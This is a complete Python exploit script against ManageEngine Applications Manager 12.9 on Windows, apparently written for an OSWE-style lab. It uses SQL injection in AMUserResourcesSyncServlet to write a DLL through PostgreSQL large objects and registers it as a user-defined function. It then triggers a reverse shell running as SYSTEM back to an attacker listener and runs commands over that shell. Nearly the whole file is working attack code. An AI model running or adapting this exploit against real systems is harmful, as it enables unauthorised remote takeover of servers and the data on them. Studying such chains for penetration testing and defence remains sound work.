#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ManageEngine Applications Manager 12.9 (Windows) - SQLi to SYSTEM shell.

The SQL injection in AMUserResourcesSyncServlet lets us run PostgreSQL
statements as the database superuser. This script:

  1. imports an arbitrary file into large object 1337 so PostgreSQL creates
     the required pg_largeobject metadata,
  2. replaces its pages with the hex-encoded PostgreSQL 9.2 x86 UDF DLL,
  3. exports the DLL to C:\\Users\\Public\\rev_shell.dll,
  4. creates and calls rev_shell(text, integer) to connect back,
  5. runs a few commands over the resulting cmd.exe shell.

The PostgreSQL service is part of ManageEngine and runs as NT AUTHORITY\\SYSTEM.
"""

import argparse
import secrets
import socket
import time
import urllib.parse
from pathlib import Path

import requests
import urllib3


urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

ENDPOINT = "/servlet/AMUserResourcesSyncServlet"
LOID = 1337
CHUNK_HEX = 4096  # one PostgreSQL large-object page = 2048 bytes = 4096 hex chars
WINDOWS_DLL = r"C:\Users\Public\rev_shell.dll"
WINDOWS_FUNCTION = "rev_shell"


def default_attacker(target):
    """Pick the host interface that routes towards the target VM."""
    host = urllib.parse.urlparse(target).hostname
    probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        probe.connect((host, 9))
        return probe.getsockname()[0]
    finally:
        probe.close()


class ManageEngineWindowsExploit:
    def __init__(self, target, payload_path, attacker, callback_port):
        self.target = target.rstrip("/")
        self.url = self.target + ENDPOINT
        self.attacker = attacker
        self.callback_port = callback_port

        self.session = requests.Session()
        self.session.verify = False
        self.session.trust_env = False

        self.payload = Path(payload_path).read_bytes()
        self.payload_hex = self.payload.hex()

    def check_target(self):
        response = self.session.get(self.target + "/index.do", timeout=30)
        print(
            "[*] Target: HTTP %s, Server=%s"
            % (response.status_code, response.headers.get("Server"))
        )
        if response.status_code != 200:
            raise RuntimeError("target /index.do did not return HTTP 200")

    def inject(self, sql, label):
        user_id = "1;%s;--" % sql
        response = self.session.get(
            self.url,
            params={"ForMasRange": "1", "userId": user_id},
            timeout=60,
        )
        print("[*] %-28s HTTP %s" % (label, response.status_code))
        if response.status_code != 200:
            raise RuntimeError(
                "SQL injection request failed: HTTP %s body=%r"
                % (response.status_code, response.text[:300])
            )
        return response

    def upload_dll(self):
        print("[+] Uploading %d bytes of %s" % (len(self.payload), WINDOWS_DLL))
        self.inject("SELECT lo_unlink(%d)" % LOID, "delete previous LO")
        self.inject(
            r"SELECT lo_import($$C:\windows\win.ini$$,%d)" % LOID,
            "create LO metadata",
        )

        chunks = 0
        for offset in range(0, len(self.payload_hex), CHUNK_HEX):
            chunk = self.payload_hex[offset:offset + CHUNK_HEX]
            if chunks == 0:
                sql = (
                    "UPDATE PG_LARGEOBJECT SET data=decode($$%s$$, $$hex$$) "
                    "where loid=%d and pageno=%d" % (chunk, LOID, chunks)
                )
            else:
                sql = (
                    "INSERT INTO PG_LARGEOBJECT (loid,pageno,data) "
                    "VALUES (%d,%d,decode($$%s$$, $$hex$$))"
                    % (LOID, chunks, chunk)
                )
            self.inject(sql, "write page %d" % chunks)
            chunks += 1
        print("[+] Wrote %d large-object pages" % chunks)

        self.inject(
            r"SELECT lo_export(%d,$$%s$$)" % (LOID, WINDOWS_DLL),
            "export UDF DLL",
        )
        self.inject(
            r"CREATE OR REPLACE FUNCTION %s(text, integer) RETURNS void "
            r"AS $$%s$$,$$connect_back$$ LANGUAGE C STRICT"
            % (WINDOWS_FUNCTION, WINDOWS_DLL),
            "create UDF function",
        )

    def trigger(self):
        sql = r"SELECT %s($$%s$$, %d)" % (
            WINDOWS_FUNCTION,
            self.attacker,
            self.callback_port,
        )
        return self.inject(sql, "trigger reverse shell")

    def close(self):
        self.session.close()


def recv_until(sock, marker, timeout):
    data = b""
    deadline = time.monotonic() + timeout
    socks = sock
    socks.settimeout(0.5)
    while time.monotonic() < deadline:
        try:
            chunk = socks.recv(4096)
        except socket.timeout:
            continue
        if not chunk:
            break
        data += chunk
        if marker in data:
            break
    return data


def run_shell(sock, commands):
    sock.settimeout(1)
    time.sleep(0.5)
    transcript = []
    for command in commands:
        marker = "__OSWE_%s__" % secrets.token_hex(4)
        sock.sendall((command + "\r\n").encode("ascii"))
        sock.sendall(("echo " + marker + "\r\n").encode("ascii"))
        data = recv_until(sock, marker.encode("ascii"), 15)
        text = data.decode("cp437", errors="replace")
        print("\n[>] %s" % command)
        if text.strip():
            print(text.rstrip())
        if marker.encode("ascii") not in data:
            raise RuntimeError("timed out waiting for shell output marker")
        transcript.append((command, text))
    return transcript


def main():
    parser = argparse.ArgumentParser(
        description="ManageEngine 12.9 Windows SQLi -> large object UDF -> SYSTEM shell"
    )
    parser.add_argument(
        "-t", "--target", default="https://192.168.217.133:8443",
        help="Base URL of the Windows ManageEngine lab",
    )
    parser.add_argument(
        "--payload",
        default=str(Path(__file__).resolve().parent / "payload" / "rev_shell.dll"),
    )
    parser.add_argument(
        "--attacker",
        help="Host IP the target connects back to (default: route to target)",
    )
    parser.add_argument("--port", type=int, default=4444)
    parser.add_argument(
        "--no-listener",
        action="store_true",
        help="Only stage and trigger the shell; use your own listener",
    )
    args = parser.parse_args()

    attacker = args.attacker or default_attacker(args.target)
    print("[*] Callback address: %s:%d" % (attacker, args.port))
    exploit = ManageEngineWindowsExploit(
        args.target, args.payload, attacker, args.port
    )

    listener = None
    shell = None
    try:
        exploit.check_target()
        if not args.no_listener:
            listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            listener.bind(("0.0.0.0", args.port))
            listener.listen(1)
            listener.settimeout(20)
            print("[*] Listener ready on 0.0.0.0:%d" % args.port)

        exploit.upload_dll()
        exploit.trigger()

        if listener is None:
            print("[+] Shell triggered. Connect your external listener.")
            return

        print("[*] Waiting for the System shell to connect back...")
        try:
            shell, peer = listener.accept()
        except socket.timeout as exc:
            raise RuntimeError(
                "no callback received. The DLL may already be loaded and "
                "locked from an earlier run; restart ManageEngine and retry."
            ) from exc
        print("[+] Shell connected from %s:%d" % peer)

        commands = [
            "whoami",
            "hostname",
            "ver",
            "echo OSWE_WINDOWS_RCE_OK",
            r"dir C:\Users\Public\rev_shell.dll",
        ]
        run_shell(shell, commands)
        try:
            shell.sendall(b"exit\r\n")
        except OSError:
            pass
        print("\n[+] Done.")
    finally:
        if shell is not None:
            shell.close()
        if listener is not None:
            listener.close()
        exploit.close()


if __name__ == "__main__":
    main()
